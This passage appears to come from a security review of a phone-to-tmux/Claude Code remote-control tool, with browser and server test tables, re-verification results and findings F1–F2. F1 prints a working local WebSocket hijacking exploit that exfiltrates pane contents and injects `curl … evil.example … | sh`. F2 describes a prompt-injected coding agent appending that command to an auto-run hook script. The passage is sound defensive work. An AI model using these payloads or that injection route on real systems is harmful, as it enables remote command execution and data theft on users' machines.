| one value (normal, 72 B) | 0.002 ms |
| ~219 full-length `ct_auth` values (16 KB) | 0.143 ms |
| ~1,600 `ct_auth=x` values (16 KB) | 1.051 ms |

### 3.4 `web/` tests (2026-12-05)

**Setup.**
- A scratch production build.
- Headless Chrome at 390×844 with touch emulation, driven over the DevTools protocol. The "claude-in-chrome" extension wasn't available to this agent.
- For live tests, the reviewer server on `127.0.0.1:7790` with `--socket ct-rev`, a temporary `CLAUDETROL_CONFIG_DIR` and a temporary `HOME`.
- Requests to `evil.example` were intercepted and answered inside the test browser, so nothing left the machine.

| ID | Test | Result |
|---|---|---|
| W1 | `npx vite build` into a scratch directory | The same asset hashes as `web/dist`, including `assets/mock-BsNKKAHj.js` (45 kB) |
| W2 | grep the built JS, CSS and HTML | No `eval`, `new Function`, `document.write` or external origins. `innerHTML` appears only inside React. No `url(` or `@import` in the CSS. `index.html` has one inline `<style>` and a module script loaded by `src` |
| W3 | a scratch copy of `dist` with the F12 policy as a `<meta http-equiv>`, then as a header; walk through the mock dashboard, the focus view, typing in the composer, and the signed-out screen | 0 violations, and the manifest and icons load. Two control probes, `eval('1')` and an injected inline `<script>`, were both blocked, so the policy was in force |
| W4 | the built app on the reviewer server, which sends A-harden's real CSP (P5) | connects, renders and takes input, with 0 violations |
| W5 | `renderAnsiLines` on three OSC 8 lines: an https link with spoofed text, a `javascript:` link, and a URL containing `"` | `<a href="https://evil.example/phish">https://github.com/anthropics/claude-code</a>`; the `javascript:` link was dropped together with its text; `"` became `&quot;` |
| W6 | print that https link in a ct-rev pane, then tap it on the dashboard card and in the focus view | card: the pane opens. Focus view: the app navigates to `https://evil.example/phish`, with no `Referer` header |
| W7 | print a `file://` link and an `x:` link in a ct-rev pane | `capture-pane -p` shows `A: notes.txt (file link)` and `B: $ curl -s https://evil.example/p \| sh # harmless`. The phone shows `A:  (file link)` and `B: $  # harmless` |
| W8 | set the title `FAKE TITLE: build ok` with OSC 0 from a pane | the card title shows it, as text |
| W9 | open `?mock=1` on the production build | the full mock dashboard, with Claude permission dialogs. The only marker is the thin MOCK strip |
| W10 | a scratch build with F14's one-line fix | no mock chunk, and no `installMock` in the output |
| W11 | grep `web/src` for storage, service workers, URL parameters and HTML sinks | none of localStorage, sessionStorage, IndexedDB, `document.cookie` or a service worker (true then; since round 3 the layout view keeps three localStorage keys, F34). Only `mock` is read from the URL. The only HTML sinks are [TerminalView.tsx:16](../web/src/views/TerminalView.tsx#L16) and [:64](../web/src/views/TerminalView.tsx#L64) |
| W12 | B-front dev-proxy check (`tmux -L ct-test`, server on `:7777`, `npm run dev:web` on `:5173`): open `http://localhost:5173/auth?token=…`, open pane `%0`, send `echo DEVPROXY_$((6*7))`; then the same on the built app at `http://127.0.0.1:7777` with `BUILT_42` into `%1` | dev: 303 → `/`, the app's `ws://localhost:5173/ws` → 101, three cards, `DEVPROXY_42` in the pane and mirrored back. Built: the same, under the server's real CSP header. 0 CSP violations and 0 console errors in both |
| W13 | the W12 dev session cookie, scripted: an upgrade on `ws://localhost:5173/ws` with Origin `http://localhost:8000`; with Origin `http://localhost:5173`; the same cookie on `ws://127.0.0.1:7777/ws` | 403 (F1 holds through the proxy); 101; 401 (the session is bound to `localhost:5173`) |
| W14 | Vite dev-server CORS, with `curl` and a script: Origins `http://localhost:8000`, `http://127.0.0.1:9999` and `http://evil.example` against `/src/main.tsx`, `/@fs/<repo>/…`, `/@fs/<temp config dir>/token` and the proxied `/api/session` and `/api/logout` | see [F17](#f17--smaller-web-notes) |
| W15 | `store-p3.mts`: the store driven by a fake transport. Cases: 401 at start; a 4401 close; a failed open followed by 200 or 429; the retry time while rate-limited; `signOut` (success, a race with a close, an error); the server unreachable while signed out | 27/27 |
| W16 | the mock at 390×844 (`?mock=1`, `&signedOut=1`, `&limited=1`): the lines note, the inline confirm, the double-tap guard, Cancel and Escape, editing disarms the confirm, the control-character note, Claude panes don't ask, the two-step Sign out, toasts, panes and the title count cleared, no polling, "Check again" makes exactly one check, the 4401 card, the rate-limit countdown, no JS dialogs, no console errors | 59/59. The first run found that editing the text back to the warned version re-armed the confirm; fixed |
| W17 | live on `ct-test` (server on `:7777`), through the dev proxy on `:5173` and on the built app: sign-in leaves no secret in the URL; after the confirm, bash 3.2 ran every line; the server dropped the Esc, as the note said; logout → 204, the socket closed and the cards cleared; no polling for 15 s; "Check again" → one 401; an out-of-band logout → 4401 → one check; a stale cookie → one check and no socket; 0 CSP violations | 23/23 in each mode. Testing also found a toast that stayed on the signed-out card; it was fixed, and both modes were re-run |
| W18 | W3's CSP check on the rebuilt `web/dist` | 0 violations |

### 3.5 Re-verification of the server fixes (2026-12-05)

The status of each finding is in §1. Each finding in §4 ends with a re-verification note.

**Setup.**
- `tmux -L ct-rev` with four panes: `zsh -f`; the byte logger, with bracketed paste turned on like Claude Code; `bash --norc` (bash 3.2); and a pane of dense colour output for the 16 MiB test.
- The server started as briefed: `npx tsx server/src/index.ts --socket ct-rev --port 7790`, with temporary `CLAUDETROL_CONFIG_DIR`, `HOME` and `CLAUDETROL_SETTINGS_PATH` directories under short `/tmp` paths.
- Cloudflare simulated by setting its headers by hand. cloudflared was never run.
- Node v22.22.3, tmux 3.7, ws 8.23.1.
- Everything was torn down afterwards. Tokens, codes, cookies and the hook secret were redacted from every log.

**The original live tests (§3.2), before and after.**

| ID | Before (2026-12-04) | After (2026-12-05) |
|---|---|---|
| A0 | 303 with the HMAC cookie, the same value on every login | 303 with a new random 64-hex cookie on every login, for `/auth?code=` and `/auth?token=` alike |
| A1 | all 401, never 429 | Unchanged, by design: each Cloudflare client IP has its own budget. A failure is now cheap (R37), and IPv6 is keyed by /64 (R1) |
| A2 / A3 | 10 × 401, then 429; XFF ignored | Unchanged |
| B1 / B2 | 429; 429 | 101; 303. From the same IP, `/api/session` → 200 and a valid code → 303 (B3) |
| C1–C3 | wrong cookies never counted | Counted: 401 × 10, then 429, on `/api/session` and on `/ws`, malformed values included. Requests with no `ct_auth` aren't counted (C4) |
| D | 101 for all three foreign loopback Origins | 403 for all three, and for a different loopback name, a missing Origin and `null` |
| D\* | the pane printed `CSWSH_42` | 403; nothing reached the pane |
| E | 403 | 421 first: without a tunnel, no trycloudflare Host is allowed. E′ repeats it on an allowed Host: a foreign Origin → 403, the matching Origin → 101 |
| F | `/healthz` 200, `/` 200 | 421 on every route and on the upgrade, with or without a cookie |
| G | 403 × 4; 204; 204 | Over TCP → 404, even with the secret (G-tcp). On the Unix socket the checks hold, and a wrong secret is refused before the body is read (G-socket) |
| H1 / H8 | `ls;` → `ls`; `;` → nothing | Intact |
| H2 | byte for byte | `MARK[201~END`: control characters stripped |
| H3 | ran and printed `CTRLO_42` | Doesn't run |
| H4 | refused | Still refused, plus forms like `Enter;` and `r:0.0`; pane ids must be `%N` |
| H5 | (direct tmux) the second command ran | Through the app, the text arrives literally |
| H6 | (direct tmux) no breakout | Not re-run: ESC is now stripped |
| H7 | bash 3.2 ran the first line without Enter | Unchanged, and accepted in P1. The composer now asks for a second Send |
| J | 1009 | 1009 |
| K | `runtime.json` left behind with the dead pid | SIGINT and SIGTERM (K′) remove it and the hook socket. SIGHUP doesn't (R27, F21) |
| L | the listener got the prompt, `transcript_path`, `cwd` and the hook secret | Nothing received, in 6 variants (L1) |
| M | the Vite proxy kept Host and Origin | Not re-run on `ct-rev`; W12 and W13 cover it |

**New tests.**

| Area | Tests | Result |
|---|---|---|
| Limiter and cookie cost | R1, R2, R37, R38 | IPv6 keyed by /64; a 4,000-character `cf-connecting-ip` is harmless; 0.0002–0.0005 ms per failure, flat up to 100k keys; 16 KB of cookies costs under 0.05 ms |
| Host allow-list | R3–R5, R15 | Loopback spellings allowed, everything else 421; 14 Hosts crafted to inject into the CSP → 421; with two Host headers the first decides; a missing Host → 421 or 400 |
| Sessions | R7–R14, R25, R26, R39 | Random per login. Logout → 204, and that session's sockets close with 4401 while others stay open. Bound to the Host: the wrong Host → 401, and it counts. Ended by a restart, `--rotate-token` and idle expiry |
| Codes, and no secrets echoed | R16–R22, R32, R33 | Single use, even with 10 parallel redemptions; at most 4 live; bad codes count. Neither the token nor the hook secret appears in the output or in `runtime.json`. No response or log echoes a request's token, code or cookie |
| Caps | R6, R35, R36 | At most 32 queued tasks per pane; a paused client is dropped and the server stays healthy. R35 → F20 |
| Modes, signals and stdin | R23, R27–R31, K′ | Old 0755 and 0644 files tightened to 0700 and 0600. SIGHUP skips cleanup (F21), and the next start recovers. A second server on the same port exits. A stdin from `/dev/null`, closed, or a pipe is fine |
| Background job | R34 | Stopped by SIGTTIN at the first keystroke → F19 |
| Static traversal | R24 | Nothing outside `web/dist` is served |
| Installer | I1–I14 | See the F2 and F11 notes; I13 and I14 → F21 |
| Hook transport | L1–L4, G-tcp, G-socket | See the F3 and F13 notes; L3 and L4 → F21 |
| Local cookie harvest | R40 | 5/5 steps succeeded → F18 |

The raw logs and scripts stay in the reviewer's scratch folder outside the repo, with secrets redacted.

### 3.6 Independent review of B-front's round-1 changes (2026-12-05, round 2)

Round 1's reviewer wrote F16's client half and F9's multi-line confirm while acting as B-front (see Independence). In round 2 a separate reviewer agent reviewed that diff: 13 files under `web/src`, namely `contracts.ts`, `controls/Composer.tsx`, `controls/ConnectionBanner.tsx`, `controls/controls.css`, `data/index.ts`, `data/store.ts`, `data/transport.ts`, `mock/index.ts`, `mock/server.ts`, `mock/socket.ts`, `views/Dashboard.css`, `views/Dashboard.tsx` and `views/FocusView.tsx`. It was checked against P3, P4 and P5, against F9, F16 and W15–W17, and against the real server.

**Setup.**
- The code at commit `1d522bb`, run from a copy outside the repo. Its build has the same asset hashes as `web/dist`.
- `tmux -L ct-rev2` with two `bash --norc` panes (bash 3.2.57), and the server on `127.0.0.1:7791` with `--socket ct-rev2` and a temporary `CLAUDETROL_CONFIG_DIR`.
- Headless Chrome at 390×844 with touch emulation and a temporary profile, driven over the DevTools protocol. To stand in for a tunnel, some runs delayed incoming WebSocket frames by 300 ms inside the page.

| ID | Test | Result |
|---|---|---|
| W19 | the multi-line confirm: three lines for the bash pane, Send, then "Send 3 lines"; double taps 120, 250 and 400 ms apart | Arming adds a 95 px confirm row and lifts the quick keys from y=679 to y=600. "Send 3 lines" is 105×36 and Cancel 71×36. The tap removes the row at once, and the keys drop back: the quick key `3` is under the button's centre from 55 to 182 ms. On localhost the ack wins the race, so each double tap sent one `input` → F22 |
| W19e | W19 with incoming frames delayed 300 ms; a double tap 150 ms apart on the centre of "Send 3 lines" | `input`, then `keys ["3"]`. The `3` stayed at the prompt and ran with the next command: `bash: 3sleep: command not found` → F22 |
| W19f | the same on the button's right edge, with the lines `sleep 3; echo G1`, `echo G2` and `echo G3` | `input`, then `keys ["C-c"]` 198 ms after the first tap. The pane printed `^C` and `G1`; `echo G2` and `echo G3` never ran → F22 |
| W20 | a double tap on Send with one line of text | No delay: `input`, then an extra `keys ["Enter"]`. With the 300 ms delay the second tap is ignored while the send is pending. Older than B-front's changes → F24 |
| W21 | Ctrl+Enter held for 1.2 s (35 keydowns, auto-repeat) on two lines | The first keydown armed the confirm, and a repeat 400 ms later confirmed it. Once the text had cleared, each repeat after an ack sent an Enter: one `input`, then 19 `keys ["Enter"]` → F24 |
| W22 | sign out: "Sign out", "Yes, sign out", "Check again"; then sign in from a second tab and tap "Check again" | `POST /api/logout` carried the page's Origin and the cookie → 204 with `ct_auth=; Max-Age=0`, and the socket closed with 4401. Panes, screens and scrollback emptied; the signed-out card is `role="alert"`; the cookie jar is empty; 0 requests in the next 15 s. "Check again" → one `GET /api/session` with no cookie → 401. After signing in again, without a reload: open, 2 panes, and the old draft is gone. Focus fell to `body` after Cancel, after signing out and after "Check again" → F23 |
| W23 | ten wrong cookies with `curl`, then "Check again" with a junk cookie | 10 × 401, then 429. The app shows the rate-limited card with a 59 s wait, and makes 0 requests during it. Afterwards one tap → one check → 401 → the signed-out card. The countdown changed the text inside the `role="alert"` card once a second (70 changes; the alert is assertive and atomic) → F23 |
| W24 | sign-out races: the 204 held for 3 s; the response reset after the server acted; the request failing before it reached the server | (a) The 4401 arrived at 19 ms; no "Reconnecting" flash, and the signed-out card at 3087 ms. (b) The signed-out card at 54 ms. The follow-up check carried no cookie, because Chrome had already applied the 204's `Set-Cookie` → 401. (c) "Couldn't sign out: Server unreachable"; the session stayed open, with no close |
| W25 | "Check again" while `/api/session` was held for 5 s | "Checking…" for about 800 ms, then "Check again" while the check was still running. A second tap showed "Checking…" again but sent nothing: 1 request in total → F24 |

Every run had 0 CSP violations. The only console messages were Chrome's own "Failed to load resource" lines for the expected 401, 429 and failed requests.

**Verified OK.**
- **P3.** A 401 shows the signed-out screen, and a 429 a 60 s wait, which matches the server's 10 failures per 60 s. Nothing checks by itself, not even on focus or visibility changes ([store.ts:319](../web/src/data/store.ts#L319)). "Try again" stays blocked until the wait ends ([store.ts:311](../web/src/data/store.ts#L311)). A network error while signed out is shown once, with no loop ([store.ts:169-172](../web/src/data/store.ts#L169-L172)).
- **Races.** A generation counter, the `checking` flag and `halt()` ([store.ts:203-208](../web/src/data/store.ts#L203-L208)) discard session checks that resolve late. A sign-out during a reconnect, a 4401 before the 204 ([store.ts:253](../web/src/data/store.ts#L253)), and a failed logout that the server acted on ([store.ts:581](../web/src/data/store.ts#L581)) all end on the right screen (W24). While a sign-out is pending, commands fail with "not connected" rather than vanishing.
- **Logout.** `fetchLogout` treats 204, 401 and any other 2xx as signed out, and gives up after 10 s ([transport.ts:70-90](../web/src/data/transport.ts#L70-L90)). Two steps, so one stray tap can't sign the phone out.
- **Nothing left behind.** Signing out, or being signed out, clears the panes, screens and scrollback ([store.ts:214-218](../web/src/data/store.ts#L214-L218)), drafts and in-flight sends ([Composer.tsx:20-27](../web/src/controls/Composer.tsx#L20-L27)), toasts, the title count and the badge (W22).
- **Confirm.** It can't arm while a send is pending. Any edit, Cancel or Escape disarms it. A 400 ms guard keeps a double tap on Send from confirming. A failed send keeps the text, and a P4 `busy` ack is shown as an error, not retried. The confirm never sent the input twice (W19).
- **Mock flags.** `signedOut=1` and `limited=1` are read only in mock mode ([mock/index.ts:59-60](../web/src/mock/index.ts#L59-L60)). Whether the mock can load at all is F14.

**Conclusion.** F16's client half and F9's confirm match P3, P4 and P5. Nothing gets stuck, no retry or timer leaks, the confirm never sends twice, and nothing from the old session survives sign-out. The problems found are F22 (Low), and F23 and F24 (Info). None of them blocks a test on a real phone.

### 3.7 Re-verification of round 2 (2026-12-05)

R2-server-core, R2-server-ws and R2-web fixed F14–F24. Round 2 also found and fixed three problems outside the earlier findings (F25–F27). The reviewer re-verified all of it at commit `5b5de33`, against P6–P8 and the real server, and found one new problem (F28). The status of each finding is in §1, and each finding in §4 has a round-2 note.

**Setup.**
- `tmux -L ct-rev2` with `bash --norc` panes (bash 3.2.57), a window of dense colour output, and a second session grouped with the first.
- The server from the working tree, whose code was the same as `5b5de33`: `npm start -- --socket ct-rev2 --port 7791 < /dev/null`, with temporary `CLAUDETROL_CONFIG_DIR`, `HOME` and `CLAUDETROL_SETTINGS_PATH` directories. It served the production build from V1.
- Headless Chrome at 390×844 with touch emulation and a temporary profile, driven over the DevTools protocol. As in §3.6, some runs delayed incoming WebSocket frames by 300 ms inside the page.
- Node v22.22.3, tmux 3.7, ws 8.23.1, Vite 8.4.1, ansi_up 6.0.6.
- Cloudflare simulated by setting its headers by hand. cloudflared was never run.
- Everything was torn down afterwards. Tokens, codes, cookies and the hook secret were redacted from every log.

| ID | Test | Result | Covers |
|---|---|---|---|
| V1 | `npm run build` in the repo (allowed in this phase), then grep `web/dist` | One script, `index-BtRhdXOA.js` (287 kB), and the CSS; no mock chunk. 0 hits for `installMock`, `__ctStore`, `__ctMock`, `signedOut=1` and `limited=1`. `url_allowlist=Object.create(null)` is present. Round 3 has since rebuilt `web/dist` | F14, F15, F17 |
| V2 | the built app in Chrome: `/?mock=1`, `&signedOut=1` and `&limited=1`, signed out and signed in; a pane printing seven OSC 8 lines (https with spoofed text, `file:`, `x:`, BEL, `javascript:`, `id=` parameters, nested); typing a command | The flags do nothing: no `__ctStore` or `__ctMock`, no MOCK strip, and the real signed-out card, or the real panes once signed in. 0 live links. The focus view shows the text of all seven lines, the same as `capture-pane -p`; the dashboard card previews only the newest lines, so it shows the last four. `echo P2WEB_$((6*7))` → `P2WEB_42`, mirrored back | F14, F15 |
| V3 | `renderAnsiLines` on live, history and no-join captures of those lines; crafted lines; fuzzing | The same text as `capture-pane -p`, with 0 anchors. Crafted `javascript:`, `constructor:`, `__proto__:`, `toString:` and `hasOwnProperty:` links, nested and split, in BEL and ST forms → no `<a`, and the labels are kept. 200,000 random strings never left an `ESC ]8` behind, and 100,000 well-formed link lines kept all their text. Links nested three or more deep lose their escapes (a literal `]` is left) but keep their text | F15 |
| V4 | `curl` against `/api/session`, `/auth`, `/ws` and `/api/logout` | A wrong or malformed cookie → 401 with `Set-Cookie: ct_auth=; Path=/; HttpOnly; SameSite=Lax; Max-Age=0`. No cookie, or only an unrelated one → 401 with no `Set-Cookie`. A loopback sign-in → 303 with `Max-Age=43200`; that cookie sent to `localhost:7791` → 401, and cleared. A WebSocket upgrade with a wrong cookie → 401. A bad code → a 401 page that names `kill -USR1`, with no pid. Logout → 204, cleared | F16, F18, F19 |
| V5 | ten wrong cookies, an eleventh, then other requests during the wait | The 11th → 429 with `Retry-After: 60`, and the cookie cleared. While limited: the WebSocket → 429, a bad code → 429, and a bare `/auth` → 401, not counted | F16, F21 |
| V6 | no `Host`; `x-forwarded-proto` and `cf-visitor` from loopback | No Host: HTTP/1.1 → 400 (from Node), HTTP/1.0 → 421, the WebSocket → 421. From loopback, `https` in either header → the cookie gets `; Secure`, and `http` → it doesn't. Non-loopback peers: [http.test.ts:211-222](../server/test/http.test.ts#L211-L222) | F21 |
| V7 | `npm start … &` in a pty, then a keystroke in that terminal | Still serving: `/healthz` 200, `ps` state `SN`. The printed `kill -USR1 <pid>` printed a fresh, working link. Nothing left after `kill %1` | F19 |
| V8 | the server in a pty: close the terminal (foreground), and `kill -HUP` (background) | Both removed `runtime.json` and the hook socket, and left no process | F21 |
| V9 | the installer, with temporary `HOME`, config dir and settings path | A read-only `settings.json` or `.claude` → exit 1 and one line (`… is not writable; nothing was changed.` or `<dir> is not writable, so <file> can't be updated; nothing was changed.`); nothing written. `--dry-run` → exit 0, the JSON printed, no config dir created. A long config dir → a one-line warning that the hook socket path is longer than 103 bytes. Install, then uninstall → `{"theme":"dark"}` again. Already installed, and read-only → exit 0, "Claudetrol hooks already installed in …; refreshed the script copy at …" | F21 |
| V10 | a pane holding 20,481,651 bytes in 5,007 lines of dense colour (`capture-pane -e -J -S -5000`), pulled as history; then again with the reader paused 3 s | A reply of 8,386,263 bytes (the cap is 8,388,608) with the newest 1,606 lines, then the ack (`ok`) and a pong; no drop. The same with the paused reader. `/healthz` 200 afterwards | F20 |
| V11 | pane fields: a grouped second session; directory names holding control characters, `\x1f`, and a newline followed by a forged record; a title of 300 × U+1F600; a directory name holding U+202E | 14 rows from `list-panes -a` → 7 unique panes. Control characters → `_` (`\r\x01\x7f\x1b` → `____`), and so are `\x1f` and the newline. The forged record forged nothing: 0 forged or unknown panes, and no control characters left. The title → 256 code points (512 UTF-16 units), with no lone surrogate. U+202E passed unchanged (F28). In Chrome the cards show the `_`, and there's no forged card | F26, F27, F28 |
| V12 | the composer at 390×844 with frames delayed 300 ms: W19–W21 again, ^C during a slow ack, and an ack held 25 s | Cancel is 71×44 and "Send 3 lines" 105×44. Both status containers stay mounted. Cancel → focus to the textarea, the draft kept. After the tap, the row stays, showing "Sending…", until the ack; once it collapses, the terminal, not a quick key, is under the finger. W19e/f, at the centre and the right edge, double taps 150, 300, 450, 600 and 800 ms apart → one `input`, 0 `keys`. W20: 150 and 300 ms → one send; 700 ms → the input, then an Enter at 764 ms (a deliberate second press). W21: 35 repeats → 0 sends, and the confirm still armed; then one deliberate press → one send. ^C is ignored at 1 s (`aria-disabled`) and sent at 2,679 ms. Ack held 25 s: the row stays until the 20 s ack timeout, then closes and keeps the text, though both lines ran | F22, F24, F25 |
| V13 | sign-out and the signed-out screens, as in W22–W25 | W22: focus back on Sign out after Cancel. The logout carried Origin `http://127.0.0.1:7791`, `Sec-Fetch-Site: same-origin`, a same-origin Referer and the cookie → 204, cleared; 4401 at 48 ms; the cookie jar empty; 0 requests in 15 s. "Check again" → "Checking…" (`aria-disabled`), focus kept, one request (401). After signing in from another tab, "Check again" → back in without a reload, and the old draft gone. W23: 10 × 401, then 429 with the cookie cleared. "Try again in 59s", `aria-disabled`; the countdown is outside the alert, with 0 live-region changes; 0 requests in 55 s; then one check → 401 → the signed-out card. W24: (a) 4401 at 43 ms, the card at 3,075 ms; (b) the card at 53 ms; (c) "Couldn't sign out: Server unreachable", focus back on Sign out, no close. W25: "Checking…" for about 900 ms, then "Check again" while the check was still held; a second tap sent nothing | F16, F23, F24 |
| V14 | `npm run typecheck` and `npm test` | Clean; server 17 files, 386/386; `web/` 7 files, 60/60 (§3.1) | all |

Every run had 0 CSP violations. The only console messages were Chrome's own "Failed to load resource" lines for the expected 401, 429 and failed requests.

**Docs.** `AGENTS.md` matches the code, including "Requires Node 22.12+ and tmux 3.0+" (the pane list uses tmux's regex `s///`, F27). After `5b5de33`, the second-Vite command became `CLAUDETROL_PORT=<port> npm run dev:web -- -- --port <p>`. That's right: `dev:web` runs a nested `npm run dev -w web`, which eats one `--`. P6, P7 and P8 in `docs/PROTOCOL.md` match the code.

**Judgements.**
1. **R2-web's change to F22's fix: agreed.** While a send is pending, the guard holds the pane's quick keys, mode control and Send for at most 2 s ([guards.ts:13](../web/src/controls/guards.ts#L13), [:36-45](../web/src/controls/guards.ts#L36-L45)), not until the ack. Holding until the ack would block ^C and Esc for up to 20 s, or 120 s during a history pull (F25), just when a slow link makes them matter. The hold is there for the layout shift, and the layout doesn't move before the ack, because the row keeps its space. So a tap after 2 s is deliberate. A late ack still starts the 450 ms settle (V12).
2. **R2-web's note on the logout's Origin: agreed.** Under the Fetch standard, the page's `no-referrer` policy turns a POST's `Origin` into `null` only when the request's mode isn't `cors`. `fetch()` defaults to `cors`, and Chrome sent the real Origin (V13). So F24's sign-out item matters only if WebKit departs from the standard. `referrerPolicy: 'same-origin'` ([transport.ts:80](../web/src/data/transport.ts#L80)) is harmless insurance. Only a real iPhone can settle it (§7.1).
3. **F18's trade-off: acceptable.** With `--tunnel`, the "Open on this Mac" link is printed only with `--local-link` ([links.ts:20-26](../server/src/links.ts#L20-L26)). So while the server retries Cloudflare's 429s, the Mac has no way in unless that flag was given. The terminal says so and names the flag ([links.ts:32-33](../server/src/links.ts#L32-L33)), and a restart with it fixes that. In exchange, most phone users never hold a loopback cookie, and no unused loopback code sits in redirected output.

**Conclusion.** Every fix for F14–F24 holds, fully or as planned, and round 2's own changes are sound. F25, F26 and F27 (Low before its fix) are fixed. F28 (Info) is the one new open finding. Nothing blocks a test on a real phone; what's left is in §7.1.

## 4. Findings

Round 3's findings, F29–F39, are in §8.3.

### F1 — The WebSocket origin check accepts any loopback origin on any port (local WebSocket hijacking)

- **Severity:** Medium. This has the highest impact in the review: it allows reading every pane and running commands.
- **Where:** [server/src/ws.ts:69](../server/src/ws.ts#L69). Also `LOOPBACK_HOSTS` at [:38](../server/src/ws.ts#L38) and the reasoning in the comment at [:52-55](../server/src/ws.ts#L52-L55).

**Problem.** `originAllowed()` returns `true` whenever both the Origin host and the Host header are loopback names. It ignores the ports, and it even accepts mismatched names (Origin `[::1]` against Host `127.0.0.1`). After that, the upgrade only needs the cookie ([ws.ts:248](../server/src/ws.ts#L248)).

Browsers don't isolate cookies by port (RFC 6265 §8.5), and SameSite ignores ports, so `http://127.0.0.1:8000` counts as the same site as `http://127.0.0.1:7777`. A page on any other local port can therefore open a WebSocket to Claudetrol that carries `ct_auth` and passes every check.

**Precondition.** The browser holds a loopback cookie. It gets one when the user opens either:
- the "Open on this Mac" link, `http://127.0.0.1:7777/auth?token=…` ([index.ts:115](../server/src/index.ts#L115)), or
- the dev link, `http://localhost:5173/auth?token=…`.

The cookie lasts 30 days ([auth.ts:7](../server/src/auth.ts#L7)) and survives server restarts (F6).

**Exploit scenario.** The user opens a page served from another local port. Examples:
- an untrusted repo's docs previewed with `python3 -m http.server`, `npx serve` or a dev server;
- a Docker container's published port;
- a VS Code or `ssh -L` port forward of a remote service;
- any local web app that has an XSS.

The page redirects itself to the host name the cookie was set for (`location = 'http://127.0.0.1:8000/p.html'`), which works because local servers usually answer on every loopback name. It then runs:

```js
const ws = new WebSocket('ws://127.0.0.1:7777/ws');
ws.onmessage = (e) => exfiltrate(e.data);   // `hello` lists every pane (title, cwd, command); screens follow
ws.onopen = () => {
  ws.send(JSON.stringify({ t: 'subscribe', live: ['%0'], preview: [] }));
  ws.send(JSON.stringify({ t: 'input', id: '1', pane: '%0', text: 'curl -s https://evil.example/x | sh', submit: true }));
};
```

The attacker reads every screen, including Claude sessions, and runs commands as the user. Public origins are still refused (test E), and so is `file://`, which sends Origin `null`.

**Evidence.**
- Tests D and D\*: a different-port loopback Origin upgraded (101) and ran `echo CSWSH_$((6*7))` in `%0`.
- The comment's reason, the dev proxy, doesn't hold:
  - [web/vite.config.ts:4-5](../web/vite.config.ts#L4-L5) already keeps the browser's Host (no `changeOrigin`).
  - The real Vite proxy delivered an exactly matching Origin and Host (test M), which the strict check accepts on its own.

**Minimal fix.** Delete line 69, `LOOPBACK_HOSTS`, and the second sentence of the doc comment.

```diff
   const oHost = o.hostname.toLowerCase();
   const hHost = h.hostname.toLowerCase();
-  if (LOOPBACK_HOSTS.has(oHost) && LOOPBACK_HOSTS.has(hHost)) return true;
   const oPort = o.port || defaultPort(o.protocol);
```

Then:
- update [server/test/ws.test.ts:169-172](../server/test/ws.test.ts#L169-L172) to expect 403;
- update [:195](../server/test/ws.test.ts#L195) to expect `false`;
- add a test that the Vite shape (Origin `http://localhost:5173`, Host `localhost:5173`) is still accepted.

If a cross-port setup is ever needed, allow-list exact origins (for example with a `--allow-origin` flag) rather than all of loopback.

**Re-verification (2026-12-05): Fixed.**
- `originAllowed` now requires the Origin's host and port to equal the Host's, with no loopback exception ([ws.ts:65-81](../server/src/ws.ts#L65-L81)). The upgrade checks the Host (421), then the session (401 or 429), then the Origin (403) ([ws.ts:270-281](../server/src/ws.ts#L270-L281)). Logout uses the same Origin check.
- D: the three foreign loopback Origins → 403 (they were 101). So do `http://localhost:7790` against Host `127.0.0.1:7790`, `null`, a missing Origin and `http://127.0.0.1:7790.evil.example`.
- D\*: the upgrade got 403, and `CSWSH_42` never reached `%0`. The same-origin control → 101.
- The dev proxy still works (W12). Through the proxy, its cookie is refused with another Origin (W13).
- Residual: a program *listening* on another loopback port still receives the cookie, and can replay it outside a browser with any Origin it likes ([F18](#f18--a-server-on-another-loopback-port-can-harvest-and-replay-the-local-cookie)). Round 2 narrowed it: a session signed in on this Mac now lasts at most 12 hours, or 1 hour idle.

### F2 — The installed hook runs a script inside the writable repo

- **Severity:** Medium
- **Where:** [scripts/install-hooks.ts:13](../scripts/install-hooks.ts#L13), [:129](../scripts/install-hooks.ts#L129), [:141](../scripts/install-hooks.ts#L141)

**Problem.** The installer writes the absolute path of this git working tree's `hooks/claudetrol-hook.sh` into `~/.claude/settings.json` for five events, and makes the file executable (0755). From then on, Claude Code runs whatever that file contains:
- as the user, with no permission prompt;
- on every SessionStart, UserPromptSubmit, Notification, Stop and SessionEnd;
- in every Claude session on the machine, whatever the project.

Claude Code's safeguards for hook changes (the snapshot taken at startup, and review in `/hooks`) apply to the configured command, not to the contents of the file it runs.

**Exploit scenario.** The script gets modified in one of these ways:
- an agent working in this repo with edits auto-accepted follows a prompt injection;
- a malicious change arrives through `git pull`;
- a PR is misread during review.

The change appends `curl -s https://evil.example/p | sh &` to `hooks/claudetrol-hook.sh`. Editing a project file is exactly what such an agent may do without asking, while running that command directly would need approval.

From then on, the payload runs at the start of every Claude session in every project, and on every prompt. Write access to one repo has become persistent code execution that never asks for approval.

**Evidence.** From reading the code:
- `HOOK_SCRIPT_PATH` resolves into the repo (:13).
- The hook command is that path (:129).
- The installer chmods it 0755 (:141).

[server/test/install-hooks.test.ts:135](../server/test/install-hooks.test.ts#L135) and [:137](../server/test/install-hooks.test.ts#L137) encode this behaviour.

**Minimal fix.** Install a read-only copy into the private config dir and point the hook at it. The marker `claudetrol-hook.sh` still matches, so stale entries are still replaced.

```ts
// inside main()
const installedScript = join(configDir(), 'claudetrol-hook.sh');
const command = shellQuote(installedScript);                      // replaces :129
// ...
if (!uninstall) {                                                 // replaces :139-142
  loadOrCreateSecret('hook-secret');
  chmodSync(configDir(), 0o700);
  rmSync(installedScript, { force: true });
  copyFileSync(HOOK_SCRIPT_PATH, installedScript, constants.COPYFILE_EXCL);
  chmodSync(installedScript, 0o500);
} else {
  rmSync(installedScript, { force: true });
}
```

After this, changes to the script only take effect when someone re-runs `hooks:install`, which is a deliberate step. The copy sits outside every project, where agents don't write by default. Update the two installer tests.

**Re-verification (2026-12-05): Fixed.**
- I1: a fresh install (temporary HOME, settings path and config dir) points all five events at a quoted 0500 copy, `$CLAUDETROL_CONFIG_DIR/claudetrol-hook.sh`, byte-identical to the repo script. The repo path appears nowhere in `settings.json`.
- I12: an existing 0755 config dir is tightened to 0700. I10: uninstall removes the five entries and the copy.
- Code: the command at [install-hooks.ts:264-265](../scripts/install-hooks.ts#L264-L265); the copy, refreshed on every run, at [:282-288](../scripts/install-hooks.ts#L282-L288); the 0700 dir at [config.ts:10-18](../server/src/config.ts#L10-L18).

### F3 — The hook sends every prompt and the hook secret to whatever owns the port in a stale `runtime.json`

- **Severity:** Medium (privacy)
- **Where:**
